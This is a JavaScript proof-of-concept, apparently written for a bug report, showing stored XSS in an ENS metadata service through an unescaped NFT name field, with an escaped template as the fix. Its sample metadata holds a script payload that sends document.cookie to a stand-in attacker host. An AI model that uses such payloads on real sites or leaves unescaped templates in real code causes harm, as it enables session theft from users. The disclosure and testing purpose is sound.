/**
 * ENS Metadata Service - Stored XSS via NFT Metadata Name Field
 *
 * PoC Simulation: Demonstrates the XSS vulnerability in template-document.ts
 *
 * Run: node test-xss.mjs
 */

import { JSDOM } from 'jsdom';

// ============================================================
// STEP 1: Simulate attacker-controlled NFT metadata
// ============================================================

// This is what an attacker sets in their NFT's metadata JSON
const maliciousNFTMetadata = {
  name: 'free-money</title><script>fetch("https://ATTACKER.com/steal?cookie="+encodeURIComponent(document.cookie))</script>',
  description: 'Claim your free ENS rewards!',
  image: 'https://images.example.com/avatar.png',
  network: 'mainnet'
};

const safeNFTMetadata = {
  name: 'Cool NFT #123',
  description: 'A unique ENS NFT',
  image: 'https://images.example.com/avatar.png',
  network: 'mainnet'
};

// ============================================================
// STEP 2: Vulnerable template (mirrors src/template-document.ts)
// ============================================================

function vulnerableTemplate(metadata) {
  return `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>${metadata.name}</title>
  <style>
    body {
      margin: 0;
      padding: 0;
      background-color: #212121;
      display: flex;
      justify-content: center;
      align-items: center;
      height: 100vh;
    }
    img {
      max-width: 60%;
      max-height: 60%;
      border-radius: 8px;
      box-shadow: 0 0 20px rgba(0, 0, 0, 0.5);
      animation: fadeIn 1s ease-in-out;
    }
    @keyframes fadeIn {
      0% { opacity: 0; }
      100% { opacity: 1; }
    }
  </style>
</head>
<body>
  <img src="${metadata.image}" alt="${metadata.name}" />
</body>
</html>`;
}

function safeTemplate(metadata) {
  const escapeHtml = (str) => {
    return str
      .replace(/&/g, '&amp;')
      .replace(/</g, '&lt;')
      .replace(/>/g, '&gt;')
      .replace(/"/g, '&quot;')
      .replace(/'/g, '&#039;');
  };

  return `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>${escapeHtml(metadata.name)}</title>
  <style>
    body {
      margin: 0;
      padding: 0;
      background-color: #212121;
      display: flex;
      justify-content: center;
      align-items: center;
      height: 100vh;
    }
    img {
      max-width: 60%;
      max-height: 60%;
      border-radius: 8px;
      box-shadow: 0 0 20px rgba(0, 0, 0, 0.5);
      animation: fadeIn 1s ease-in-out;
    }
    @keyframes fadeIn {
      0% { opacity: 0; }
      100% { opacity: 1; }
    }
  </style>
</head>
<body>
  <img src="${metadata.image}" alt="${escapeHtml(metadata.name)}" />
</body>
</html>`;
}

// ============================================================
// STEP 3: Simulate browser rendering
// ============================================================

function simulateBrowserRender(htmlContent) {
  const dom = new JSDOM(htmlContent, {
    runScripts: 'dangerously',
    url: 'https://metadata.ens.domain/'
  });
  return dom;
}

// ============================================================
// TEST 1: Vulnerable template with malicious metadata
// ============================================================

console.log('='.repeat(70));
console.log('TEST 1: Vulnerable Template + Malicious NFT Metadata');
console.log('='.repeat(70));
console.log();

const vulnerableHTML = vulnerableTemplate(maliciousNFTMetadata);
console.log('[Generated HTML - first 800 chars]:');
console.log('-'.repeat(70));
console.log(vulnerableHTML.substring(0, 800));
console.log('...[truncated]');
console.log();

// Check if script tag is present in the HTML
const hasScriptTag = vulnerableHTML.includes('<script>fetch(');
const hasClosingTitle = maliciousNFTMetadata.name.includes('</title>');

console.log('[Security Analysis]:');
console.log(`  Malicious name contains </title>: ${hasClosingTitle ? 'YES ⚠️' : 'NO'}`);
console.log(`  Script tag present in output:     ${hasScriptTag ? 'YES ⚠️' : 'NO'}`);
console.log();

// Simulate browser rendering
try {
  const dom = simulateBrowserRender(vulnerableHTML);
  const window = dom.window;

  console.log('[Browser Execution Result]:');
  console.log(`  Document title:     "${window.document.title}"`);
  console.log(`  Scripts in DOM:     ${window.document.scripts.length}`);

  const scripts = Array.from(window.document.scripts).map(s => s.textContent.substring(0, 50));
  console.log(`  Script content:     ${scripts[0] || 'none'}`);

  const titleElement = window.document.querySelector('title');
  console.log(`  Title element:      ${titleElement ? titleElement.textContent : 'NOT FOUND'}`);

  console.log();
  if (hasScriptTag) {
    console.log('  ❌ VULNERABLE: Malicious script tag present in HTML output');
    console.log('  ❌ XSS WOULD FIRE in real browser when rendered');
  }

  dom.window.close();
} catch (e) {
  console.log(`  Error in rendering: ${e.message}`);
}

console.log();

// ============================================================
// TEST 2: Safe template with same malicious metadata
// ============================================================

console.log('='.repeat(70));
console.log('TEST 2: Safe Template + Same Malicious NFT Metadata');
console.log('='.repeat(70));
console.log();

const safeHTML = safeTemplate(maliciousNFTMetadata);
const safeHasScriptTag = safeHTML.includes('<script>fetch(');
const safeHasHtmlEntities = safeHTML.includes('&lt;script&gt;');

console.log('[Generated HTML - first 800 chars]:');
console.log('-'.repeat(70));
console.log(safeHTML.substring(0, 800));
console.log('...[truncated]');
console.log();

console.log('[Security Analysis]:');
console.log(`  Script tag present:  ${safeHasScriptTag ? 'YES ❌' : 'NO ✅'}`);
console.log(`  HTML-encoded script: ${safeHasHtmlEntities ? 'YES ✅' : 'NO ❌'}`);

console.log();

// ============================================================
// TEST 3: Verify validateParameters doesn't block NFT metadata
// ============================================================

console.log('='.repeat(70));
console.log('TEST 3: validateParameters vs NFT Metadata Name');
console.log('='.repeat(70));
console.log();

console.log('[validateParameters / isSafeTokenOrName]:');
console.log('  Purpose:  Validates ENS names from URL parameters');
console.log('  Method:   normalize() + DOMPurify.sanitize()');
console.log('  Blocks:   < > characters via DOMPurify');
console.log('  Applied to: URL path parameter (e.g., attacker.eth)');
console.log();
console.log('[NFT Metadata name field]:');
console.log('  Source:   NFT contract metadata JSON');
console.log('  Not validated by validateParameters');
console.log('  Returned raw by avatarResolver.getMeta()');
console.log('  Bypasses all sanitization');
console.log();
console.log('  Result:   validateParameters does NOT protect NFT metadata fields');
console.log('            The attacker controls NFT metadata, not URL params');
console.log();

console.log('='.repeat(70));
console.log('CONCLUSION');
console.log('='.repeat(70));
console.log();
console.log('  Finding:   Stored XSS via NFT metadata name field');
console.log('  Severity:  Critical');
console.log('  Attack:    Attacker mints NFT with malicious name, sets as ENS avatar');
console.log('  Trigger:   User visits metadata service with Sec-Fetch-Dest: document');
console.log('  Impact:    Cookie theft, session hijack, DOM manipulation');
console.log();
console.log('  Root cause:');
console.log('    src/template-document.ts line 3:');
console.log('      <title>${metadata.name}</title>  ← NO ESCAPING');
console.log();
console.log('  Why validateParameters fails:');
console.log('    NFT metadata name bypasses URL param validation entirely');
console.log();
